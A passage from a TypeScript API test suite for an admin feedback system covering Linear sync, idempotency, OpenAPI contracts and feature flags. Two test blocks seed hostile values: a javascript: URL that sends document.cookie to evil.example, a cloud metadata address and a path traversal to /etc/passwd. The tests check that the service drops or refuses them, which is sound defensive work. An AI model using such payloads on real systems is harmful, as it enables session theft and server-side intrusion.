    expect(effects.linearIssuesChecked - effects.linearIssuesSkipped).toBe(1);
  });

  /**
   * THE CURSOR IS REAL, AND IT WALKS THE CANDIDATE SET RATHER THAN THE ANSWER.
   * Most candidates move nothing, so a page can be EMPTY and still have a next
   * cursor — keying the walk on a returned row would re-examine everything
   * between it and the end of the batch, forever.
   */
  it("walks the candidate set one page at a time", async () => {
    /**
     * SEEDED FIRST, SO IT HAS THE LOWEST ID AND IS EXAMINED FIRST — and it
     * never moves. That is what makes this a test of the CURSOR rather than of
     * the candidate set shrinking underneath it: a row that moves drops out of
     * "open AND linked" and would let a walk that ignored its cursor still
     * finish, one row per page, for the wrong reason.
     */
    const stuck = await seedFeedback({
      userId: reporter.id,
      message: "Bliver liggende",
      createdAt: "2026-08-03 07:59:59.000000+00",
      linearIssueIdentifier: uniq("OSO-P0"),
    });
    const first = await seedFeedback({
      userId: reporter.id,
      message: "Første i køen",
      createdAt: "2026-08-03 08:00:00.000000+00",
      linearIssueIdentifier: uniq("OSO-P1"),
    });
    const second = await seedFeedback({
      userId: reporter.id,
      message: "Anden i køen",
      createdAt: "2026-08-03 08:00:01.000000+00",
      linearIssueIdentifier: uniq("OSO-P2"),
    });

    const byIdentifier = await identifiersFor([stuck, first, second]);
    stubLinear({
      issueState: async (identifier) => {
        const feedback = byIdentifier.get(identifier);
        return feedback === first || feedback === second
          ? { identifier, stateType: "completed" }
          : { identifier, stateType: "started" };
      },
    });

    const seen: number[] = [];
    let cursor: string | null = null;
    let pages = 0;
    do {
      const url: string =
        cursor == null
          ? `${SYNC}?limit=1`
          : `${SYNC}?limit=1&cursor=${encodeURIComponent(cursor)}`;
      const res = await send("POST", url, siteAdmin);
      expect(res.statusCode).toBe(200);
      expect(res.json().page.limit).toBe(1);
      // At most ONE candidate is examined per page, so at most one row moves.
      expect(res.json().meta.sideEffects.linearIssuesChecked).toBeLessThanOrEqual(1);
      seen.push(...(res.json().data as { id: number }[]).map((r) => r.id));
      cursor = res.json().page.nextCursor as string | null;
      pages += 1;
    } while (cursor != null && pages < 200);

    // A walk that ignored its cursor would examine `stuck` on every page —
    // it never leaves the candidate set — and never reach the two behind it.
    expect(pages).toBeLessThan(200);
    expect(seen).toContain(first);
    expect(seen).toContain(second);
    expect((await feedbackRow(first)).status).toBe("solved");
    expect((await feedbackRow(second)).status).toBe("solved");
    // Only ever forward: still in flight on Linear, so untouched.
    expect((await feedbackRow(stuck)).status).toBe("open");
  });

  it("refuses a cursor minted by a different collection (§1.3)", async () => {
    stubLinear();
    const list = await get("/api/v1/admin/feedbacks?limit=1", siteAdmin);
    const foreign = list.json().page.nextCursor as string;

    const res = await send(
      "POST",
      `${SYNC}?limit=1&cursor=${encodeURIComponent(foreign)}`,
      siteAdmin,
    );
    expect(res.statusCode).toBe(400);
    expect(res.json().error.code).toBe("cursorMismatch");
  });

  it("refuses an unknown query parameter", async () => {
    stubLinear();
    expect((await send("POST", `${SYNC}?limitt=5`, siteAdmin)).statusCode).toBe(400);
  });
});

// D11 — `can` corresponds to what the routes do, in BOTH directions

describe("AdminFeedback.can corresponds to the routes", () => {
  afterEach(() => {
    setLinearClient(null);
    setTranscriptionClient(null);
    setAudioTranscoder(null);
    process.env.THETA_EMAILS_ENABLED = "0";
    resetConfig();
  });

  async function readCan(id: number): Promise<Record<string, boolean>> {
    const res = await get(`/api/v1/admin/feedbacks?limit=100`, siteAdmin);
    const row = (res.json().data as { id: number; can: Record<string, boolean> }[]).find(
      (r) => r.id === id,
    );
    expect(row).toBeDefined();
    return row!.can;
  }

  /**
   * `false` MUST MEAN THE ROUTE REFUSES. This is the direction that catches a
   * capability advertising a decision nothing enforces — and it is the
   * direction nobody tests, which is how "the server allows it, the UI just
   * never offers it" became a shipped bug class.
   */
  it("false everywhere with nothing configured, and every route refuses", async () => {
    const { id } = await submitFeedback({ message: "Intet konfigureret", voice: true });

    expect(await readCan(id)).toEqual({
      setStatus: true,
      createLinearIssue: false,
      transcribe: false,
      reply: false,
      linkLinearIssue: false,
    });

    expect(
      (await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin)).statusCode,
    ).toBe(422);
    expect(
      (await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin)).statusCode,
    ).toBe(422);
    expect(
      (
        await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, {
          subject: "Emne",
          body: "Besked",
        })
      ).statusCode,
    ).toBe(422);
  });

  /** `true` MUST MEAN THE ROUTE SUCCEEDS — the other half of D11. */
  it("true everywhere with everything configured, and every route succeeds", async () => {
    stubLinear();
    setAudioTranscoder({ toWav: async (data: Buffer) => data });
    setTranscriptionClient({ configured: true, transcribe: async () => "tekst" });
    process.env.THETA_EMAILS_ENABLED = "1";
    resetConfig();
    const outbox = installMailOutbox();

    try {
      const { id } = await submitFeedback({ message: "Alt konfigureret", voice: true });

      expect(await readCan(id)).toEqual({
        setStatus: true,
        createLinearIssue: true,
        transcribe: true,
        reply: true,
        linkLinearIssue: true,
      });

      expect(
        (await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin)).statusCode,
      ).toBe(200);
      expect(
        (await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin)).statusCode,
      ).toBe(200);
      expect(
        (
          await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, {
            subject: "Emne",
            body: "Besked",
          })
        ).statusCode,
      ).toBe(200);
      expect(outbox.ofKind("feedback_reply")).toHaveLength(1);
    } finally {
      restoreMailOutbox();
    }
  });

  /**
   * A ROW-LEVEL `false`, with everything configured: `transcribe` is about the
   * ROW (is there a memo?) and `reply` is about the ROW (is there an address?),
   * so a per-row capability must not be a per-deployment one.
   */
  it("is per-row where the predicate is per-row", async () => {
    stubLinear();
    setAudioTranscoder({ toWav: async (data: Buffer) => data });
    setTranscriptionClient({ configured: true, transcribe: async () => "tekst" });
    process.env.THETA_EMAILS_ENABLED = "1";
    resetConfig();

    const withVoice = await submitFeedback({ message: "Med memo", voice: true });
    const textOnly = await submitFeedback({ message: "Kun tekst" });
    const orphan = await seedFeedback({
      userId: null,
      message: "Ingen forfatter",
      createdAt: "2026-08-10 08:00:00.000000+00",
    });

    expect((await readCan(withVoice.id)).transcribe).toBe(true);
    expect((await readCan(textOnly.id)).transcribe).toBe(false);
    expect((await readCan(orphan)).reply).toBe(false);
    // …and Linear is per-deployment, so it does not vary by row.
    expect((await readCan(textOnly.id)).createLinearIssue).toBe(true);

    // The refusals match, row by row.
    expect(
      (await send("POST", `/api/v1/admin/feedbacks/${textOnly.id}/transcribe`, siteAdmin))
        .json().error.code,
    ).toBe("nothingToTranscribe");
    expect(
      (
        await send("POST", `/api/v1/admin/feedbacks/${orphan}/reply`, siteAdmin, {
          subject: "Emne",
          body: "Besked",
        })
      ).json().error.code,
    ).toBe("noRecipientAddress");
  });
});

// The document

describe("the four integrations in the OpenAPI document", () => {
  it("are internal operations that exist and no longer say 501", async () => {
    const doc = await get("/api/v1/openapi.json");
    const paths = doc.json().paths;

    for (const path of [
      "/admin/feedbacks/sync-linear",
      "/admin/feedbacks/{id}/linear-issue",
      "/admin/feedbacks/{id}/transcribe",
      "/admin/feedbacks/{id}/reply",
    ]) {
      const op = paths[path].post;
      expect(op).toBeTruthy();
      expect(op["x-theta-tier"]).toBe("internal");
      expect(op["x-theta-visibility"]).toBe("staff");
      // The stubs advertised themselves as unbuilt. They are built.
      expect(JSON.stringify(op)).not.toContain("SHAPED, NOT BUILT");
      expect(op.summary).not.toContain("(501)");
    }

    // The collection action answers a PAGE, like every other collection (D4).
    expect(
      paths["/admin/feedbacks/sync-linear"].post.responses["200"].content[
        "application/json"
      ].schema.properties.page,
    ).toBeTruthy();
  });

  /**
   * `repliedAt` MEANS QUEUED, AND THE CONTRACT IS WHERE THAT HAS TO BE SAID
   * It was true in a source comment, where no client can read it. A divergence
   * this size — the field says "answered" for an address that will never
   * accept the mail — belongs on the wire, in the description the generated
   * client turns into JSDoc.
   */
  it("says on the wire that repliedAt means queued, not delivered", async () => {
    const doc = await get("/api/v1/openapi.json");
    const schema = doc.json().components.schemas.AdminFeedback;
    const description = String(schema.properties.repliedAt.description ?? "");

    expect(description).toContain("QUEUED");
    expect(description).toContain("not when it was delivered");

    // The `can` block publishes the operations that act on this row.
    expect(Object.keys(schema.properties.can.properties).sort()).toEqual([
      "createLinearIssue",
      "linkLinearIssue",
      "reply",
      "setStatus",
      "transcribe",
    ]);

    // The reply body is a NAMED component, so the generated client gets a type.
    expect(doc.json().components.schemas.ReplyToFeedback).toBeTruthy();
  });

  /** The four upstream codes are in the published vocabulary (D5/D15). */
  it("publishes the new problem codes", async () => {
    const doc = await get("/api/v1/openapi.json");
    const codes = doc.json().components.schemas.ErrorDetail.properties.code.enum as string[];
    for (const code of [
      "integrationNotConfigured",
      "nothingToTranscribe",
      "noRecipientAddress",
      "emailDisabled",
      "linearUnavailable",
      "mediaUnreadable",
      "audioTranscodeFailed",
      "transcriptionUnavailable",
      // The loser of a race for one feedback's Linear issue.
      "linearIssueInFlight",
    ]) {
      expect(codes).toContain(code);
    }
  });

  /**
   * A CODE WITH NO STATUS THAT CAN DELIVER IT IS HALF A CONTRACT. The four
   * upstream codes were published while no operation declared a 502 response,
   * so a consumer generating its handling from the document could not reach
   * them — and regenerating the document would not have fixed it, because the
   * status list is in `http/define-route.ts` (review batch 6, minor).
   */
  it("declares the 502 that carries the upstream codes", async () => {
    const doc = await get("/api/v1/openapi.json");
    const paths = doc.json().paths;

    for (const path of [
      "/admin/feedbacks/{id}/linear-issue",
      "/admin/feedbacks/{id}/transcribe",
    ]) {
      expect(Object.keys(paths[path].post.responses)).toEqual(
        expect.arrayContaining(["409", "502"]),
      );
      expect(paths[path].post.responses["502"].content["application/json"].schema.$ref).toBe(
        "#/components/schemas/Error",
      );
    }
  });
});

// Review batch 6 — the four defects in the admin-feedback integrations.

/**
 * WHAT THESE FOUR BLOCKS PIN, AND WHY THEY ARE WRITTEN AS COUNTS
 * Every one of them was PROVED against a real database before it was fixed,
 * and each asserts the thing the proof measured rather than the reasoning
 * around it:
 *
 *  1. `createIssue` IS CALLED ONCE for two concurrent taps carrying DIFFERENT
 *     `Idempotency-Key`s — which is what a UI double-click sends, because
 *     `@theta/api-client` mints a fresh key per POST. The old handler
 *     serialised only on the KEY, so two keys meant two issues in Linear and
 *     one of them recorded nowhere. A COUNT, not an argument about locking.
 *
 *  2. NO POOLED CONNECTION IS `idle in transaction` while Linear is being
 *     talked to. `pg_stat_activity` is asked from INSIDE the stub, which is
 *     the only place that can tell.
 *
 *  3. A STRING A MEMBER WROTE IS NEVER REPUBLISHED AS A MEDIA URL. The
 *     legacy `POST /theta/feedback` takes any `z.string()`, and the v1
 *     serializer used to hand it to a platform admin in a field documented as
 *     "A media URL".
 *
 *  4. AN UNSAFE STORED PATH IS THE CONTRACT'S `null`, not a throw: `502
 *     mediaUnreadable` on transcribe and a degraded issue body on
 *     linear-issue, never a `500 internalError`.
 */

const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

/** Backends of THIS test database sitting inside an open transaction. */
async function idleInTransaction(): Promise<number> {
  const rows = await admin<{ n: number }[]>`
    SELECT count(*)::int AS n
      FROM pg_stat_activity
     WHERE datname = current_database()
       AND state = 'idle in transaction'`;
  return Number(rows[0]!.n);
}

describe("linear-issue: one issue per feedback, enforced rather than inspected", () => {
  afterEach(() => setLinearClient(null));

  /**
   * THE PROOF IS `calls`, AND THE OLD HANDLER ANSWERED 2.
   *
   * Two taps, two keys, one feedback. The idempotency claim serialises only
   * requests that SHARE a key, so it does nothing here; what has to hold is a
   * constraint on the ROW. The loser is told `409 linearIssueInFlight` — an
   * honest answer it can retry — rather than being handed a second issue.
   */
  it("creates ONE issue for two simultaneous taps under DIFFERENT keys", async () => {
    let release!: () => void;
    const inFlight = new Promise<void>((resolve) => {
      release = resolve;
    });
    let calls = 0;
    const created: string[] = [];
    stubLinear({
      createIssue: async () => {
        calls += 1;
        const n = calls;
        await inFlight;
        created.push(`OSO-${n}`);
        return {
          id: `uuid-${n}`,
          identifier: `OSO-${n}`,
          url: `https://linear.app/x/${n}`,
        };
      },
    });

    const { id } = await submitFeedback({ message: "Dobbeltklik, to nøgler" });
    const url = `/api/v1/admin/feedbacks/${id}/linear-issue`;

    const a = send("POST", url, siteAdmin, {}, { idempotencyKey: randomUUID() });
    const b = send("POST", url, siteAdmin, {}, { idempotencyKey: randomUUID() });

    await sleep(200);
    release();
    const [first, second] = await Promise.all([a, b]);

    expect(calls).toBe(1);
    expect([first.statusCode, second.statusCode].sort()).toEqual([200, 409]);

    const loser = first.statusCode === 409 ? first : second;
    expect(loser.json().error.code).toBe("linearIssueInFlight");

    // EVERY ISSUE THAT EXISTS IN LINEAR IS ON THE ROW. That is the invariant
    // the old handler broke: it created OSO-1 and OSO-2 and recorded one.
    const row = await feedbackRow(id);
    expect(created).toEqual([row.linear_issue_identifier]);
  });

  /** A retry after the winner finished is the ordinary inspection path. */
  it("lets the loser through once the winner has recorded the issue", async () => {
    let calls = 0;
    stubLinear({
      createIssue: async () => {
        calls += 1;
        return LINEAR_ISSUE;
      },
    });

    const { id } = await submitFeedback({ message: "Igen bagefter" });
    const url = `/api/v1/admin/feedbacks/${id}/linear-issue`;

    expect((await send("POST", url, siteAdmin, {}, { idempotencyKey: randomUUID() })).statusCode).toBe(200);
    const again = await send("POST", url, siteAdmin, {}, { idempotencyKey: randomUUID() });

    expect(again.statusCode).toBe(200);
    expect(again.json().data.linearIssueIdentifier).toBe("OSO-42");
    expect(calls).toBe(1);
  });

  /**
   * A CLAIM IS NOT A TOMBSTONE. Linear refusing releases it, so the next tap
   * is a first attempt — the row must not be stranded by an outage.
   */
  it("releases the claim when Linear refuses, so the next tap can try", async () => {
    let calls = 0;
    stubLinear({
      createIssue: async () => {
        calls += 1;
        if (calls === 1) throw new LinearError("upstream on fire");
        return LINEAR_ISSUE;
      },
    });

    const { id } = await submitFeedback({ message: "Først nede, så oppe" });
    const url = `/api/v1/admin/feedbacks/${id}/linear-issue`;

    const failed = await send("POST", url, siteAdmin, {}, { idempotencyKey: randomUUID() });
    expect(failed.statusCode).toBe(502);
    expect((await feedbackRow(id)).linear_issue_identifier).toBeNull();

    const retried = await send("POST", url, siteAdmin, {}, { idempotencyKey: randomUUID() });
    expect(retried.statusCode).toBe(200);
    expect(calls).toBe(2);
    expect((await feedbackRow(id)).linear_issue_identifier).toBe("OSO-42");
  });

  /**
   * A CLAIM THAT NOBODY WILL EVER COME BACK FOR MUST NOT STRAND THE ROW.
   * The takeover window is derived from the work the claim covers, so this
   * plants an obviously dead one rather than waiting for it.
   */
  it("takes over a claim that has stood past the window", async () => {
    let calls = 0;
    stubLinear({
      createIssue: async () => {
        calls += 1;
        return LINEAR_ISSUE;
      },
    });

    const { id } = await submitFeedback({ message: "Forladt krav" });
    await admin`
      UPDATE feedbacks
         SET linear_issue_claimed_at = now() - interval '2 days',
             linear_issue_claimed_by = ${siteAdmin.id}
       WHERE id = ${id}`;

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);
    expect(res.statusCode).toBe(200);
    expect(calls).toBe(1);
    expect((await feedbackRow(id)).linear_issue_identifier).toBe("OSO-42");
  });

  /** A recorded issue leaves no claim behind — the row is done, not busy. */
  it("clears the claim when the issue is recorded", async () => {
    stubLinear();
    const { id } = await submitFeedback({ message: "Krav ryddet" });
    expect(
      (await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin)).statusCode,
    ).toBe(200);

    const rows = await admin<{ claimed_at: Date | null }[]>`
      SELECT linear_issue_claimed_at AS claimed_at FROM feedbacks WHERE id = ${id}`;
    expect(rows[0]!.claimed_at).toBeNull();
  });

  /**
   * D13's OTHER half, and it has to be answered BEFORE the outbound call now
   * that the claim is committed ahead of it: one key pointed at a second
   * feedback must not create an issue and then refuse.
   */
  it("409s a key reused for a different feedback, without calling Linear", async () => {
    let calls = 0;
    stubLinear({
      createIssue: async () => {
        calls += 1;
        return LINEAR_ISSUE;
      },
    });

    const first = await submitFeedback({ message: "Første" });
    const second = await submitFeedback({ message: "Anden" });
    const key = randomUUID();

    expect(
      (
        await send("POST", `/api/v1/admin/feedbacks/${first.id}/linear-issue`, siteAdmin, {}, {
          idempotencyKey: key,
        })
      ).statusCode,
    ).toBe(200);

    const reused = await send(
      "POST",
      `/api/v1/admin/feedbacks/${second.id}/linear-issue`,
      siteAdmin,
      {},
      { idempotencyKey: key },
    );
    expect(reused.statusCode).toBe(409);
    expect(reused.json().error.code).toBe("idempotencyKeyReused");
    expect(calls).toBe(1);
    expect((await feedbackRow(second.id)).linear_issue_identifier).toBeNull();
  });

  /** The same key after a failure is not burned either. */
  it("does not burn the caller's key when Linear refuses", async () => {
    let calls = 0;
    stubLinear({
      createIssue: async () => {
        calls += 1;
        if (calls === 1) throw new LinearError("upstream on fire");
        return LINEAR_ISSUE;
      },
    });

    const { id } = await submitFeedback({ message: "Samme nøgle igen" });
    const url = `/api/v1/admin/feedbacks/${id}/linear-issue`;
    const key = randomUUID();

    expect((await send("POST", url, siteAdmin, {}, { idempotencyKey: key })).statusCode).toBe(502);
    const retried = await send("POST", url, siteAdmin, {}, { idempotencyKey: key });
    expect(retried.statusCode).toBe(200);
    expect(retried.json().data.linearIssueIdentifier).toBe("OSO-42");
  });
});

describe("linear-issue: the network is not inside a transaction", () => {
  afterEach(() => setLinearClient(null));

  /**
   * `pg_stat_activity` FROM INSIDE THE STUB. A connection held across an
   * `issueCreate` plus one `uploadFile` per attachment — 30 s each, and the
   * attachment count is submitter-controlled — is a tenth of the pool pinned
   * by one admin click.
   */
  it("holds no open transaction while Linear is being talked to", async () => {
    const held: number[] = [];
    stubLinear({
      createIssue: async () => {
        held.push(await idleInTransaction());
        return LINEAR_ISSUE;
      },
      uploadFile: async () => {
        held.push(await idleInTransaction());
        return null;
      },
    });

    const { id } = await submitFeedback({ message: "Tre billeder", images: 3 });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);

    expect(res.statusCode).toBe(200);
    // Three uploads and the create: every one of them measured.
    expect(held).toHaveLength(4);
    expect(held).toEqual([0, 0, 0, 0]);
  });

  /** The transcribe route was already three transactions; it stays that way. */
  it("holds no open transaction while the transcriber is working", async () => {
    const held: number[] = [];
    setAudioTranscoder({
      toWav: async (data: Buffer) => {
        held.push(await idleInTransaction());
        return data;
      },
    });
    setTranscriptionClient({
      configured: true,
      transcribe: async () => {
        held.push(await idleInTransaction());
        return "hej med dig";
      },
    });

    const { id } = await submitFeedback({ message: "Med memo", voice: true });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);

    expect(res.statusCode).toBe(200);
    expect(held).toEqual([0, 0]);

    setAudioTranscoder(null);
    setTranscriptionClient(null);
  });

  /**
   * THE FAN-OUT IS BOUNDED AT THE INPUT. Without a `.max()` an ordinary
   * member decides how many 30-second uploads one admin click performs.
   */
  it("refuses a submission with more attachments than the bound", async () => {
    const ids: number[] = [];
    for (let n = 0; n < MAX_FEEDBACK_IMAGE_UPLOADS + 1; n += 1) {
      ids.push(await seedUpload({ userId: reporter.id }));
    }

    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "For mange billeder",
      imageUploadIds: ids,
    });

    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("validationFailed");
    expect(JSON.stringify(res.json().error.fields)).toContain("imageUploadIds");
  });

  /**
   * A pre-0019 row's untyped `image_urls` ARRAY never passed through
   * `CreateFeedbackBodySchema` at all, so the bound has to hold at the ROUTE
   * as well. The same stored file is named many times, so every entry is a
   * real `uploadFile` the old code would have made.
   */
  it("copies at most the bound many attachments out of a legacy row", async () => {
    let copies = 0;
    stubLinear({
      uploadFile: async () => {
        copies += 1;
        return "https://uploads.linear.app/asset";
      },
    });

    const uploadId = await seedStoredUpload({ userId: reporter.id });
    const stored = (
      await admin<{ url: string }[]>`SELECT url FROM uploads WHERE id = ${uploadId}`
    )[0]!.url;

    const id = await seedFeedback({
      userId: reporter.id,
      message: "Gammel række med for mange billeder",
      createdAt: "2026-07-10 08:10:00.000000+00",
      imageUrls: Array.from({ length: MAX_FEEDBACK_IMAGE_UPLOADS + 5 }, () => stored),
    });

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);
    expect(res.statusCode).toBe(200);
    expect(copies).toBe(MAX_FEEDBACK_IMAGE_UPLOADS);
  });
});

describe("AdminFeedback never republishes a string a member wrote", () => {
  /** The row a member can write today through the still-live legacy route. */
  const hostile = {
    voiceUrl: "javascript:fetch('https://evil.example/'+document.cookie)",
    imageUrls: [
      "https://evil.example/pixel.gif?who=admin",
      "http://169.254.169.254/latest/meta-data/",
      "/uploads/default/original/1X/gammelt-billede.png",
    ],
  };

  async function hostileRow(): Promise<number> {
    return seedFeedback({
      userId: reporter.id,
      message: "Ondsindet vedhæftning",
      createdAt: "2026-07-11 09:00:00.000000+00",
      voiceUrl: hostile.voiceUrl,
      imageUrls: hostile.imageUrls,
    });
  }

  it("emits null and drops what it did not build, on the list", async () => {
    const id = await hostileRow();
    const res = await get("/api/v1/admin/feedbacks?q=Ondsindet", siteAdmin);
    expect(res.statusCode).toBe(200);

    const item = (
      res.json().data as {
        id: number;
        voiceUrl: string | null;
        imageUrls: string[];
      }[]
    ).find((row) => row.id === id)!;
    expect(item).toBeTruthy();

    // A field documented as "A media URL" must not carry `javascript:`.
    expect(item.voiceUrl).toBeNull();
    // The one storage path this service could have written survives; the two
    // absolute URLs a member chose do not.
    expect(item.imageUrls).toEqual(["/uploads/default/original/1X/gammelt-billede.png"]);

    const whole = res.body;
    expect(whole).not.toContain("evil.example");
    expect(whole).not.toContain("javascript:");
    expect(whole).not.toContain("169.254.169.254");
  });

  it("emits null on every other surface that answers one row", async () => {
    const id = await hostileRow();
    const res = await send("PATCH", `/api/v1/admin/feedbacks/${id}`, siteAdmin, {
      status: "solved",
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.voiceUrl).toBeNull();
    expect(res.body).not.toContain("evil.example");
  });
});

describe("readStoredFile answers null where its contract says null", () => {
  afterEach(() => {
    setLinearClient(null);
    setTranscriptionClient(null);
    setAudioTranscoder(null);
  });

  const UNSAFE = "/uploads/../../../../etc/passwd";

  it("resolves null for an unsafe key rather than throwing", async () => {
    await expect(readStoredFile({ url: UNSAFE })).resolves.toBeNull();
    await expect(uploadStore().get("../../../../etc/passwd")).resolves.toBeNull();
  });

  it("502s mediaUnreadable on transcribe, never 500", async () => {
    setAudioTranscoder({ toWav: async (data: Buffer) => data });
    setTranscriptionClient({ configured: true, transcribe: async () => "hej" });

    const id = await seedFeedback({
      userId: reporter.id,
      message: "Usikker sti",
      createdAt: "2026-07-12 09:00:00.000000+00",
      voiceUrl: UNSAFE,
    });

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);
    expect(res.statusCode).toBe(502);
    expect(res.json().error.code).toBe("mediaUnreadable");
  });

  it("degrades the issue body on linear-issue, never 500", async () => {
    let description = "";
    stubLinear({
      createIssue: async (input) => {
        description = input.description;
        return LINEAR_ISSUE;
      },
    });

    const id = await seedFeedback({
      userId: reporter.id,
      message: "Usikker sti på et billede",
      createdAt: "2026-07-12 09:10:00.000000+00",
      imageUrls: [UNSAFE],
    });

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);
    expect(res.statusCode).toBe(200);
    expect(description).toContain("Billede:");
  });
});

// OSO-433 — GET /admin/feedbacks/counts, the triage facets

/**
 * THE NUMBERS THE FILTER TABS SHOW, AND WHY THEY ARE NOT A `total`.
 *
 * The legacy `counts{}` block travelled with page 1 of the collection, which
 * §1.3 forbids and which disagreed with itself from page 2. This is an
 * aggregate resource beside the list — `/group-locations` beside
 * `/groups?location=` — and the property that makes such a pair honest is that
 * both run ONE predicate. So the assertions here are not "the number is 2":
 * they are "the number is what the list under the same filters returns", which
 * is the only thing a facet can promise.
 *
 * Every row is seeded with a marker word and every read is scoped with `?q=`,
 * so the file's other feedback rows — seeded by the describes above, in the
 * same database — cannot move these numbers.
 */
describe("GET /api/v1/admin/feedbacks/counts", () => {
  const marker = "facettest";

  beforeAll(async () => {
    await seedFeedback({
      userId: reporter.id,
      message: `${marker} åben en`,
      createdAt: "2026-06-01 08:00:00.000000+00",
    });
    await seedFeedback({
      userId: reporter.id,
      message: `${marker} åben to`,
      createdAt: "2026-06-01 08:00:01.000000+00",
      linearIssueIdentifier: "THE-433",
    });
    await seedFeedback({
      userId: reporter.id,
      message: `${marker} løst`,
      createdAt: "2026-06-01 08:00:02.000000+00",
      status: "solved",
    });
    await seedFeedback({
      userId: reporter.id,
      message: `${marker} ignoreret`,
      createdAt: "2026-06-01 08:00:03.000000+00",
      status: "ignored",
    });
  });

  it("counts each status, and `all` is their sum", async () => {
    const res = await get(
      `/api/v1/admin/feedbacks/counts?q=${marker}`,
      siteAdmin,
    );
    expect(res.statusCode).toBe(200);
    const counts = res.json().data;
    expect(counts).toEqual({ all: 4, open: 2, solved: 1, ignored: 1, awaitingFixReply: 0 });
    expect(counts.all).toBe(counts.open + counts.solved + counts.ignored);
  });

  /**
   * The one assertion the whole design rests on. A facet that narrows by a
   * different rule than its drill-down is worse than no facet — the tab says
   * three, the page shows one, and only the tab is believed.
   */
  it("agrees with the list under the same filters", async () => {
    const counts = await get(
      `/api/v1/admin/feedbacks/counts?q=${marker}`,
      siteAdmin,
    );
    for (const status of ["open", "solved", "ignored"] as const) {
      const list = await get(
        `/api/v1/admin/feedbacks?q=${marker}&status=${status}&limit=50`,
        siteAdmin,
      );
      expect(list.json().data.length).toBe(counts.json().data[status]);
    }

    const linked = await get(
      `/api/v1/admin/feedbacks?q=${marker}&hasLinearIssue=true&limit=50`,
      siteAdmin,
    );
    const linkedCounts = await get(
      `/api/v1/admin/feedbacks/counts?q=${marker}&hasLinearIssue=true`,
      siteAdmin,
    );
    expect(linkedCounts.json().data.all).toBe(linked.json().data.length);
    expect(linkedCounts.json().data.all).toBe(1);
  });

  /** `status` is the field being faceted, so naming it is a client bug. */
  it("refuses `status`, which would make every tab report its own filter", async () => {
    const res = await get(
      "/api/v1/admin/feedbacks/counts?status=open",
      siteAdmin,
    );
    expect(res.statusCode).toBe(400);
  });

  it("refuses a plain user with 403 and anonymous with 401", async () => {
    expect(
      (await get("/api/v1/admin/feedbacks/counts", reporter)).statusCode,
    ).toBe(403);
    expect((await get("/api/v1/admin/feedbacks/counts")).statusCode).toBe(401);
  });

  it("declares the aggregate carve-out on the wire and in the document", async () => {
    const res = await get("/api/v1/admin/feedbacks/counts", siteAdmin);
    expect(res.json().meta.scope).toBe("administrative");

    const doc = await get("/api/v1/openapi.json");
    const operation = doc.json().paths["/admin/feedbacks/counts"].get;
    expect(operation["x-theta-aggregate-scope"]).toBe("administrative");
    expect(operation["x-theta-tier"]).toBe("internal");
    expect(operation["x-theta-visibility"]).toBe("staff");
  });
});

/**
 * ============================================================================
 * PER-GROUP EXPERIMENT FLAGS — the only supported way to enable one
 * ============================================================================
 *
 * `group_features` is staff-writable by RLS, so without these routes the
 * answer to "how do I turn group bots on for this group" is an INSERT run by
 * hand against production. That is what they exist to replace, and it is why
 * the refusals below matter as much as the success: a group's OWN admin must
 * not be able to enable an experiment for themselves, or the flag is just a
 * second `group_bots.enabled` and the operator controls nothing.
 */
describe("admin — per-group experiment flags", () => {
  let flagGroup: SeededGroup;
  let groupAdmin: SeededUser;

  beforeAll(async () => {
    flagGroup = await createGroup({ privacyLevel: "public_group", slug: uniq("flaggruppe") });
    groupAdmin = await createUser({ name: "Gruppeadmin uden staff" });
    cookies[groupAdmin.id] = await signIn(groupAdmin.id);
    await createMembership(groupAdmin.id, flagGroup.id, { role: "admin" });
  });

  const put = (url: string, user: SeededUser | null, body: unknown) =>
    app.inject({
      method: "PUT",
      url,
      headers: { ...CLIENT, ...(user ? { cookie: cookies[user.id]! } : {}) },
      payload: body as object,
    });

  it("lists nothing for a group nobody has considered", async () => {
    const res = await get(`/api/v1/admin/groups/${flagGroup.id}/features`, siteAdmin);
    expect(res.statusCode).toBe(200);
    expect(res.json().data.features).toEqual([]);
  });

  it("turns an experiment on, and reports it back", async () => {
    const res = await put(
      `/api/v1/admin/groups/${flagGroup.slug}/features/group_bots`,
      siteAdmin,
      { enabled: true },
    );
    expect(res.statusCode).toBe(200);
    expect(res.json().data.features).toEqual([{ feature: "group_bots", enabled: true }]);
  });

  /** Repeating it is the same result — the body IS the whole state of the flag. */
  it("is idempotent without an Idempotency-Key", async () => {
    const again = await put(
      `/api/v1/admin/groups/${flagGroup.id}/features/group_bots`,
      siteAdmin,
      { enabled: true },
    );
    expect(again.statusCode).toBe(200);
    expect(again.json().data.features).toHaveLength(1);
  });

  it("switches it off again — a row of false, not a deleted row", async () => {
    const res = await put(
      `/api/v1/admin/groups/${flagGroup.id}/features/group_bots`,
      siteAdmin,
      { enabled: false },
    );
    expect(res.json().data.features).toEqual([{ feature: "group_bots", enabled: false }]);
  });

  /**
   * THE REFUSAL THAT MATTERS. A group admin administers the group; that is not
   * the same authority as deciding which experiments the platform runs there.
   */
  it("refuses the group's own admin", async () => {
    const read = await get(`/api/v1/admin/groups/${flagGroup.id}/features`, groupAdmin);
    expect(read.statusCode).toBe(403);

    const write = await put(
      `/api/v1/admin/groups/${flagGroup.id}/features/group_bots`,
      groupAdmin,
      { enabled: true },
    );
    expect(write.statusCode).toBe(403);

    // And it did not take effect.
    const after = await get(`/api/v1/admin/groups/${flagGroup.id}/features`, siteAdmin);
